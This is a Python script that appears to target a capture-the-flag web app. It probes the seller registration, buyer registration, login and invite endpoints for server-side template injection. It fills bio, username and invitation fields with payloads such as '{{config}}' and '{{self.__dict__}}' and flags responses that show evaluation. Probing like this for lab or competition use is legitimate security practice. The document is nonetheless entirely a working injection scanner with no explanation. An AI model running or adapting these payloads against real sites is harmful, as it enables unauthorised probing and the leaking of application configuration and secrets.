import requests
import random
import string

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_str():
    return ''.join(random.choices(string.ascii_lowercase, k=6))

ssti_payloads = [
    "{{7*7}}",
    "{{config}}",
    "{{self.__dict__}}",
    "{{g}}",
    "{{request}}",
    "${7*7}",
    "${{7*7}}",
    "<%= 7*7 %>",
    "#{7*7}",
    "*{7*7}"
]

print("=== TESTING SSTI / TEMPLATE INJECTION ===")
for p in ssti_payloads:
    u = f"u_{rand_str()}"

    # 1. Test Seller Registration & Login with SSTI in bio / username
    r_reg_s = requests.post(f"{BASE_URL}/register/seller", json={
        "username": u,
        "password": "pass",
        "bio": p,
        "activated": False
    })
    
    r_log_s = requests.post(f"{BASE_URL}/login/seller", json={"username": u, "password": "pass"})
    if "49" in r_reg_s.text or "49" in r_log_s.text:
        print(f"[+] SSTI FOUND IN SELLER! Payload: {p}")
        print(f"    Reg body: {r_reg_s.text}")
        print(f"    Log body: {r_log_s.text}")

    # 2. Test Buyer Registration & Login with SSTI in username
    b_user = f"b_{rand_str()}_{p}"
    r_reg_b = requests.post(f"{BASE_URL}/register/buyer", json={"username": b_user, "password": "pass"})
    r_log_b = requests.post(f"{BASE_URL}/login/buyer", json={"username": b_user, "password": "pass"})
    if "49" in r_reg_b.text or "49" in r_log_b.text or "config" in r_log_b.text.lower():
        print(f"[+] SSTI FOUND IN BUYER! Payload: {p}")
        print(f"    Log body snippet: {r_log_b.text[:200]}")

    # 3. Test Buyer Invite with SSTI
    s = requests.Session()
    b_u = f"b_{rand_str()}"
    s.post(f"{BASE_URL}/register/buyer", json={"username": b_u, "password": "pass"})
    s.post(f"{BASE_URL}/login/buyer", json={"username": b_u, "password": "pass"})
    r_inv = s.post(f"{BASE_URL}/buyer/invite", json={"invitation": p})
    if "49" in r_inv.text or "config" in r_inv.text.lower():
        print(f"[+] SSTI FOUND IN BUYER INVITE! Payload: {p}")
        print(f"    Inv body: {r_inv.text}")
